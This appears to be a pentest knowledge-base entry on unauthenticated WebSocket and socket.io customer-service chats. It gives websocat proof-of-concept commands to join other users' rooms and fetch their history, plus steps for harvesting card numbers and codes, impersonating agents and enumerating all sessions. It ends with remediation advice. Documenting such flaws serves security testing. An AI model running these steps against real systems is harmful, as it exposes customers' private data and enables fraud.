---
title: Customer Service IM / WebSocket Unauthenticated (Subscribing to Others' Sessions)
cve: None (implementation flaw)
severity: high
cvss: 8.2
product: In-house customer service system / socket.io / native WS
versions: Any
ports: 80, 443
keywords: websocket, socket.io, im, customer service, unauthenticated, room, subscribe
entry: ws://host/ws subscribes to room directly without token
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
ws://target/ws?token=xxx        ws://target/socket.io/?EIO=4&transport=websocket
/socket.io/socket.io.js         Customer service domains (kf./service./chat.)
{"room":"user_10086"} / {"type":"join"} appearing in handshake messages
```

## Prerequisites

- Ability to connect to WS (browser console or `websocat`); an authorized account.

## PoC

```bash
# 1) Connect without token, check if accepted
websocat ws://target/ws

# 2) Subscribe to another user's room
websocat -t ws://target/ws
{"action":"join","room":"user_10001"}
{"action":"history","room":"user_10001","limit":50}

# 3) socket.io variant
websocat 'wss://target/socket.io/?EIO=4&transport=websocket'
40{"room":"agent_1"}
```

## Exploitation Steps

1. Capture WS frames of your own session, record the `join`/`auth` message format.
2. Remove the token or change `room` to another user's id, check whether chat history is returned / messages can be sent.
3. On success, you can read: conversations between agents and members (often containing accounts, card numbers, verification codes), and impersonate an agent to send messages (social engineering surface).
4. Combine with `member-data-enumeration.md`: enumerate rooms to harvest all sessions site-wide.
5. Evidence: one subscribe frame + one response frame (redacted).

## Remediation and Mitigation (Hardening)

- Authenticate at the handshake stage (validate token before upgrade), reject anonymous connections;
- Validate room ownership (only allow subscribing to your own room; agent subscriptions require a role);
- Message rate limiting + auditing + do not send sensitive data and verification codes externally.

## References

- OWASP WebSocket Security Cheat Sheet.
